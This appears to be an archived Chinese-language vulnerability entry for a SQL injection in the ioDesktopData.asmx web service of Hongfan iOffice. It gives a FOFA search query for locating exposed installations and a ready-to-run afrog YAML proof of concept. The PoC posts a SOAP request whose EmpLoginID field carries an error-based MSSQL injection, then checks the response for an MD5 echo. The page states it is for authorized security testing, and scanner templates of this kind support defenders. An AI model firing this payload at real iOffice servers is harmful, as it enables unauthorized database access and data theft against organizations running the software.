---
title: 'hongfan-iodesktopdata-sqli: 红帆iOffice ioDesktopData.asmx接口SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 红帆
product: 红帆iOffice ioDesktopData
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-iodesktopdata-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_VEnHA6BWOzh40J3u2Sb08gz9vBTUS7YkDuZqHMKTEf1f7mMlPXmw5FdOlSCmiv-o74_Q9roA6Yy-gvsDCh96GPoD0UpiPHAuRbDCoP6WBAWZ4jVgY3xnD8-Xcx9_-s
references:
- https://cn-sec.com/archives/2551911.html
- https://cn-sec.com/archives/2546673.html
- https://github.com/D2550/ioffice_exp
- https://blog.csdn.net/qq_33608000/article/details/136735113
- https://www.ddpoc.com/DVB-2022-3854.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/hongfan/hongfan-iodesktopdata-sqli.yaml
---

# hongfan-iodesktopdata-sqli: 红帆iOffice ioDesktopData.asmx接口SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_VEnHA6BWOzh40J3u2Sb08gz9vBTUS7YkDuZqHMKTEf1f7mMlPXmw5FdOlSCmiv-o74_Q9roA6Yy-gvsDCh96GPoD0UpiPHAuRbDCoP6WBAWZ4jVgY3xnD8-Xcx9_-s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：红帆iOffice ioDesktopData
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: (app="红帆-ioffice" || app="红帆-HFOffice")

## PoC

```yaml
id: hongfan-iodesktopdata-sqli

info:
  name: 红帆iOffice ioDesktopData.asmx接口SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: (app="红帆-ioffice" || app="红帆-HFOffice")
  tags: hongfan,sqli
  created: 2024/03/05

set:
  randomInt: randomInt(100000, 999999)
rules:
  r0:
    request:
      method: POST
      path: /iOffice/prg/set/wss/ioDesktopData.asmx
      headers:
        Content-Type: text/xml;charset=UTF-8
      body: |
        <soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope" xmlns:tem="http://tempuri.org/">
        <soap:Header/>
        <soap:Body>
        <tem:GetDepSchedule>
        <!--type: string-->
        <tem:EmpLoginID>1'+(SELECT CHAR(103)+CHAR(105)+CHAR(75)+CHAR(83) WHERE 6621=6621 AND 7795 IN (SELECT (CHAR(113)+CHAR(118)+CHAR(106)+CHAR(122)+CHAR(113)+(select sys.fn_varbintohexstr(hashbytes('md5','{{randomInt}}')))+CHAR(113)+CHAR(118)+CHAR(113)+CHAR(120)+CHAR(113))))+'</tem:EmpLoginID>
        </tem:GetDepSchedule>
        </soap:Body>
        </soap:Envelope>
    expression: response.status == 500 && response.body.bcontains(bytes(md5(string(randomInt))))
expression: r0()
```

独立文件：[`pocs/2025/2025_hongfan-iodesktopdata-sqli-红帆ioffice-iodesktopdata-asmx接口sql注入.yaml`](../../pocs/2025/2025_hongfan-iodesktopdata-sqli-红帆ioffice-iodesktopdata-asmx接口sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-iodesktopdata-sqli.yaml
- https://cn-sec.com/archives/2551911.html
- https://cn-sec.com/archives/2546673.html
- https://github.com/D2550/ioffice_exp
- https://blog.csdn.net/qq_33608000/article/details/136735113
- https://www.ddpoc.com/DVB-2022-3854.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/hongfan/hongfan-iodesktopdata-sqli.yaml
